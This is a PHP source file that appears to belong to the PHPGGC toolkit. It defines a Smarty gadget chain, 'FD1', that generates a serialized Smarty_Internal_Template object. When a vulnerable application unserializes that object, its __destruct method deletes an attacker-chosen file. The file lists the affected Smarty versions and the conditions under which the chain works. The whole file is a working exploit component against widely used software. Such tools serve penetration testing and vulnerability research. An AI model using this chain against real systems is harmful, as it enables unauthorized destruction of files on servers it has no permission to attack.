<?php

namespace GadgetChain\Smarty;

class FD1 extends \PHPGGC\GadgetChain\FileDelete
{
    public static $version = '3.1.23 <= 4.6.5+';
    public static $vector = '__destruct';
    public static $author = 'd3adc0de';
    public static $information = '
        Smarty 3.1.11 <= 3.1.21: works only if Smarty_CacheResource was loaded before unserialize(), e.g. the app uses caching.
        For Smarty 5, use Smarty/FD2.
    ';
    public static $parameters = [
        'remote_path'
    ];

    public function generate(array $parameters)
    {
        return new \Smarty_Internal_Template($parameters['remote_path']);
    }
}